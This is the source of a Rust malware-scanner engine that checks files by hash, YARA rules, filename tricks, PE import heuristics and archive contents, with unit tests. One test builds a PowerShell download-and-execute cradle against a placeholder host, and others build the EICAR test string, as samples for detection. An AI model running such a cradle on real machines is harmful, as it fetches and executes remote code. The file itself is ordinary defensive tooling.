//! Detection engine: hashes + YARA + heuristics + archive members -> explained report.
use anyhow::{Context, Result};
use borealis_archives::{self as archives, Issue, Limits};
use borealis_core::*;
use borealis_pe::{self as pe, PeInfo, Signature};
use std::collections::{HashMap, HashSet};
use std::fs;
use std::io::Read;
use std::panic::{AssertUnwindSafe, catch_unwind};
use std::path::Path;
use std::time::Duration;

/// The built-in rules, compiled and compressed by build.rs.
static BUILTIN_RULES: &[u8] = include_bytes!(concat!(env!("OUT_DIR"), "/rules.bin"));
fn builtin_rules() -> Result<yara_x::Rules> {
    let mut b = vec![];
    flate2::read::DeflateDecoder::new(BUILTIN_RULES).read_to_end(&mut b)?;
    Ok(yara_x::Rules::deserialize(&b)?)
}
const BUILTIN_HASHES: &str = include_str!("../../../signatures/hashes.txt");
/// Larger files are hashed completely, but not content-scanned.
pub const MAX_CONTENT_SCAN: u64 = 256 << 20;

pub struct Engine {
    /// The built-in rules, then the user's own.
    rules: Vec<yara_x::Rules>,
    hashes: HashMap<String, String>,
    trusted: HashSet<String>,
    pub limits: Limits,
    pub password: Option<String>,
}

fn parse_hashes(text: &str, into: &mut HashMap<String, String>) {
    for line in text.lines().map(str::trim).filter(|l| !l.starts_with('#')) {
        let (h, name) = line.split_once(char::is_whitespace).unwrap_or((line, "Known threat"));
        if h.len() == 64 && h.bytes().all(|b| b.is_ascii_hexdigit()) {
            into.insert(h.to_lowercase(), name.trim().to_string());
        }
    }
}

/// The archive in `data`: the whole file, or the part appended to a self-extracting program.
pub fn container(data: &[u8]) -> Option<&[u8]> {
    if archives::detect(data).is_some() { return Some(data) }
    if !data.starts_with(b"MZ") { return None }
    catch_unwind(|| pe::overlay(data)).ok().flatten().and_then(archives::embedded)
}

impl Engine {
    /// Loads built-in rules plus `rules\*.yar` and `hashes.txt` from the data folder.
    pub fn new(cfg: &Config) -> Result<Self> {
        let mut rules = vec![builtin_rules().context("built-in rules")?];
        let (mut c, mut own) = (yara_x::Compiler::new(), false);
        let mut hashes = HashMap::new();
        parse_hashes(BUILTIN_HASHES, &mut hashes);
        let dir = data_dir()?;
        if let Ok(rd) = fs::read_dir(dir.join("rules")) {
            for p in rd.flatten().map(|e| e.path()).filter(|p| p.extension().is_some_and(|e| e == "yar")) {
                let text = fs::read_to_string(&p)?;
                c.add_source(text.as_str()).with_context(|| format!("rule file {}", p.display()))?;
                own = true;
            }
        }
        if let Ok(t) = fs::read_to_string(dir.join("hashes.txt")) {
            parse_hashes(&t, &mut hashes);
        }
        if own { rules.push(c.build()) }
        Ok(Self {
            rules,
            hashes,
            trusted: cfg.trusted_hashes.iter().map(|h| h.to_lowercase()).collect(),
            limits: Limits::default(),
            password: None,
        })
    }

    pub fn hash_count(&self) -> usize { self.hashes.len() }
    pub fn rule_count(&self) -> usize { self.rules.iter().map(|r| r.iter().count()).sum() }

    pub fn scan_file(&self, path: &Path) -> Result<FileReport> {
        let size = fs::metadata(path)?.len();
        let name = path.to_string_lossy().into_owned();
        if size > MAX_CONTENT_SCAN {
            let (sha256, blake3) = hash_file(path)?;
            let mut ev = self.hash_evidence(&sha256);
            ev.push(Evidence::limitation("Large file", "Only the file hash was checked (over 256 MB)"));
            return Ok(self.report(name, size, sha256, blake3, "large file".into(), ev, vec![]));
        }
        let data = fs::read(path)?;
        Ok(self.scan(&name, &data, Some(path)))
    }

    pub fn scan_bytes(&self, name: &str, data: &[u8]) -> FileReport {
        self.scan(name, data, None)
    }

    fn hash_evidence(&self, sha: &str) -> Vec<Evidence> {
        self.hashes.get(sha).map(|n| Evidence::confirmed("Known threat hash", n.clone())).into_iter().collect()
    }

    #[allow(clippy::too_many_arguments)]
    fn report(&self, path: String, size: u64, sha256: String, blake3: String, file_type: String, evidence: Vec<Evidence>, members: Vec<FileReport>) -> FileReport {
        let trusted = self.trusted.contains(&sha256);
        FileReport {
            path, size, blake3, file_type, members,
            score: if trusted { 0 } else { score(&evidence) },
            status: if trusted { Status::TrustedByUser } else { status(&evidence) },
            sha256, evidence,
        }
    }

    fn scan(&self, name: &str, data: &[u8], disk: Option<&Path>) -> FileReport {
        // A parser bug on a hostile file must not take the scanner down.
        let (mut r, _) = self.scan_single(name, data, disk);
        let Some(data) = container(data) else { return r };
        let walked = catch_unwind(AssertUnwindSafe(|| {
            let mut members = vec![];
            let issues = archives::walk(data, self.limits.clone(), self.password.as_deref(), &mut |e| {
                let mut m = match e.data {
                    Some(d) => self.scan_single(e.path, d, None).0,
                    None => self.report(e.path.into(), e.size, String::new(), String::new(), "unread".into(), vec![], vec![]),
                };
                m.evidence.extend(e.issues.iter().map(issue_evidence));
                if m.status != Status::TrustedByUser {
                    m.score = score(&m.evidence);
                    m.status = status(&m.evidence);
                }
                members.push(m);
            });
            (members, issues)
        }));
        match walked {
            Ok((members, issues)) => {
                if members.is_empty() && data.len() as u64 != r.size {
                    return r; // Not an archive after all, only similar bytes inside a program.
                }
                r.evidence.extend(issues.iter().map(issue_evidence));
                if let Some(w) = members.iter().filter(|m| m.is_threat()).max_by_key(|m| m.score) {
                    let detail = format!("{} (score {})", w.path, w.score);
                    r.evidence.push(if w.status == Status::ConfirmedMatch {
                        Evidence::confirmed("Known threat inside archive", detail)
                    } else {
                        Evidence::heuristic("Suspicious file inside archive", detail, w.score)
                    });
                }
                let unread = members.iter().filter(|m| m.evidence.iter().any(|e| e.kind == EvidenceKind::Limitation)).count();
                if unread > 0 {
                    r.evidence.push(Evidence::limitation("Archive partly inspected", format!("{unread} item(s) could not be fully checked")));
                }
                r.members = members;
            }
            Err(_) => r.evidence.push(Evidence::limitation("Archive parser failed", "The archive could not be inspected")),
        }
        if r.status != Status::TrustedByUser {
            r.score = score(&r.evidence);
            r.status = status(&r.evidence);
        }
        r
    }

    fn scan_single(&self, name: &str, data: &[u8], disk: Option<&Path>) -> (FileReport, Option<PeInfo>) {
        let (sha256, blake3) = hash_bytes(data);
        let mut ev = self.hash_evidence(&sha256);
        self.yara(data, &mut ev);
        name_heuristics(name, data, &mut ev);
        let mut info = None;
        let mut file_type = archives::detect(data).map(|k| format!("{} archive", k.name())).unwrap_or_else(|| "file".into());
        if data.starts_with(b"MZ") {
            match catch_unwind(|| pe::parse(data)) {
                Ok(Ok(p)) => {
                    file_type = format!("Windows {} ({}{})", if p.is_dll { "DLL" } else { "program" }, p.architecture, if p.is_dotnet { ", .NET" } else { "" });
                    pe_heuristics(&p, &mut ev);
                    info = Some(p);
                }
                _ => {
                    file_type = "DOS/Windows program".into();
                    ev.push(Evidence::limitation("Unreadable program structure", "The executable header could not be parsed"));
                }
            }
            if let Some(p) = disk {
                match pe::verify_signature(p) {
                    Signature::Invalid => ev.push(Evidence::heuristic("Invalid digital signature", "Signed, but Windows does not accept the signature", 30)),
                    Signature::Valid => {
                        // A valid signer lowers suspicion but never hides a confirmed match.
                        for e in ev.iter_mut().filter(|e| e.kind == EvidenceKind::Heuristic) {
                            e.weight /= 2;
                            e.detail.push_str(" [halved: validly signed]");
                        }
                    }
                    Signature::NotEmbedded => {}
                }
            }
        }
        (self.report(name.into(), data.len() as u64, sha256, blake3, file_type, ev, vec![]), info)
    }

    fn yara(&self, data: &[u8], ev: &mut Vec<Evidence>) { for r in &self.rules { Self::yara_set(r, data, ev) } }

    fn yara_set(rules: &yara_x::Rules, data: &[u8], ev: &mut Vec<Evidence>) {
        let mut s = yara_x::Scanner::new(rules);
        s.set_timeout(Duration::from_secs(20));
        let res = match s.scan(data) {
            Ok(r) => r,
            Err(e) => return ev.push(Evidence::limitation("Rule scan incomplete", e.to_string())),
        };
        for rule in res.matching_rules() {
            let (mut desc, mut weight, mut confirmed) = (String::from("Matched a detection rule"), 40u8, false);
            let (mut family, mut kind) = (None, String::new());
            for (k, v) in rule.metadata() {
                match (k, v) {
                    ("description", yara_x::MetaValue::String(s)) => desc = s.to_string(),
                    ("weight", yara_x::MetaValue::Integer(i)) => weight = i.clamp(0, 100) as u8,
                    ("confirmed", yara_x::MetaValue::Bool(b)) => confirmed = b,
                    // How ReversingLabs names the malware family and its type.
                    ("tc_detection_name", yara_x::MetaValue::String(s)) => family = Some(s.to_string()),
                    ("tc_detection_type", yara_x::MetaValue::String(s)) => kind = s.to_string(),
                    _ => {}
                }
            }
            if let Some(f) = family { (desc, confirmed) = (format!("The code matches {f} ({kind}). Rule by ReversingLabs"), true) }
            ev.push(if confirmed { Evidence::confirmed(rule.identifier(), desc) } else { Evidence::heuristic(rule.identifier(), desc, weight) });
        }
    }
}

fn issue_evidence(i: &Issue) -> Evidence {
    match i {
        Issue::Encrypted => Evidence::limitation("Encrypted", "Needs the correct password to be inspected"),
        Issue::Unsupported(k) => Evidence::limitation("Not supported yet", format!("{k}: the contents were not inspected")),
        Issue::Malformed(e) => Evidence::limitation("Damaged archive data", e.clone()),
        Issue::LimitReached(l) => Evidence::limitation("Safety limit reached", *l),
        Issue::PossibleBomb => Evidence::heuristic("Possible decompression bomb", "Expands to an extreme size", 60),
        Issue::PathTraversal => Evidence::heuristic("Path traversal", "The name tries to escape the extraction folder", 50),
        Issue::Link => Evidence::limitation("Link entry", "Links are never followed"),
    }
}

fn name_heuristics(name: &str, data: &[u8], ev: &mut Vec<Evidence>) {
    let base = name.rsplit(['\\', '/', '>']).next().unwrap_or(name).trim().to_lowercase();
    let parts: Vec<&str> = base.split('.').map(str::trim).collect();
    if let [.., doc, last] = parts[..] {
        const RUN: &[&str] = &["exe", "scr", "com", "pif", "bat", "cmd", "js", "vbs", "hta", "lnk"];
        const DOC: &[&str] = &["pdf", "doc", "docx", "xls", "xlsx", "txt", "jpg", "jpeg", "png", "mp4", "mp3"];
        if parts.len() > 2 && RUN.contains(&last) && DOC.contains(&doc) {
            ev.push(Evidence::heuristic("Disguised extension", format!("Looks like .{doc} but runs as .{last}"), 55));
        }
        if data.starts_with(b"MZ") && DOC.contains(&last) {
            ev.push(Evidence::heuristic("Program with a document name", format!("A Windows program named .{last}"), 65));
        }
    }
    if base.contains('\u{202e}') {
        ev.push(Evidence::heuristic("Reversed text in name", "Uses a hidden character that disguises the real extension", 70));
    }
    if base == "vbaproject.bin" {
        ev.push(Evidence::heuristic("Office macros", "The document contains macros. Many legitimate ones do too", 20));
    }
}

fn pe_heuristics(p: &PeInfo, ev: &mut Vec<Evidence>) {
    let has = |n: &str| p.imports.iter().any(|i| i == n || i.strip_suffix(['A', 'W']) == Some(n));
    if has("VirtualAllocEx") && has("WriteProcessMemory") && (has("CreateRemoteThread") || has("QueueUserAPC") || has("SetThreadContext")) {
        ev.push(Evidence::heuristic("Can inject code into other programs", "Imports VirtualAllocEx, WriteProcessMemory and a remote execution function. Debuggers do this too", 40));
    }
    if has("SetWindowsHookEx") && has("GetAsyncKeyState") {
        ev.push(Evidence::heuristic("Can watch keyboard input", "Imports SetWindowsHookEx and GetAsyncKeyState. Games and hotkey tools do this too", 20));
    }
    if let Some(s) = p.sections.iter().find(|s| s.executable && s.entropy > 7.4 && s.raw_size > 4096) {
        ev.push(Evidence::heuristic("Packed or encrypted code", format!("Section {} has entropy {:.2} of 8", s.name, s.entropy), 25));
    }
    if let Some(s) = p.sections.iter().find(|s| s.executable && s.writable) {
        ev.push(Evidence::heuristic("Self-modifying code section", format!("Section {} is both writable and executable", s.name), 15));
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::io::{Cursor, Write};

    fn engine() -> Engine { Engine::new(&Config::default()).unwrap() }

    /// Assembled at run time so the source itself does not trigger other scanners.
    fn eicar() -> Vec<u8> {
        [r"X5O!P%@AP[4\PZX54(P^)7CC)7}", "$EICAR-STANDARD-ANTIVIRUS", "-TEST-FILE!$H+H*"].concat().into_bytes()
    }

    fn zip_of(name: &str, d: &[u8]) -> Vec<u8> {
        let mut w = zip::ZipWriter::new(Cursor::new(vec![]));
        w.start_file(name, zip::write::SimpleFileOptions::default()).unwrap();
        w.write_all(d).unwrap();
        w.finish().unwrap().into_inner()
    }

    #[test]
    fn eicar_plain_and_nested() {
        let e = engine();
        let r = e.scan_bytes("t.com", &eicar());
        assert_eq!((r.score, r.status), (100, Status::ConfirmedMatch));
        assert!(r.evidence.iter().any(|x| x.name == "Known threat hash"));
        let z = zip_of("inner.zip", &zip_of("t.com", &eicar()));
        assert_eq!(e.scan_bytes("z.zip", &z).status, Status::ConfirmedMatch);
    }

    #[test]
    fn harmless_content() {
        let e = engine();
        assert_eq!(e.scan_bytes("notes.txt", b"shopping list").status, Status::NoIndicators);
        let own = e.scan_file(&std::env::current_exe().unwrap()).unwrap();
        assert!(own.path.ends_with(".exe"));
    }

    #[test]
    fn suspicious_content() {
        let e = engine();
        let s = format!("{}ex (New-Object Net.WebClient).Download{}('http://x.invalid')", "i", "String");
        assert_eq!(e.scan_bytes("a.ps1", s.as_bytes()).status, Status::Suspicious);
        assert_eq!(e.scan_bytes("invoice.pdf.exe", b"x").status, Status::Suspicious);
    }

    #[test]
    fn self_extracting_program() {
        let mut d = std::fs::read(std::env::current_exe().unwrap()).unwrap();
        assert!(container(&d).is_none());
        d.extend(zip_of("t.com", &eicar()));
        let r = engine().scan_bytes("setup.exe", &d);
        assert_eq!((r.members.len(), r.status), (1, Status::ConfirmedMatch));
    }

    #[test]
    fn unsupported_is_reported_not_clean() {
        assert_eq!(engine().scan_bytes("a.rar", b"Rar!\x1a\x07\x01\x00abc").status, Status::NotFullyInspected);
    }

    #[test]
    fn trusted_hash() {
        let c = Config { trusted_hashes: vec![hash_bytes(&eicar()).0], ..Config::default() };
        assert_eq!(Engine::new(&c).unwrap().scan_bytes("t", &eicar()).status, Status::TrustedByUser);
    }
}
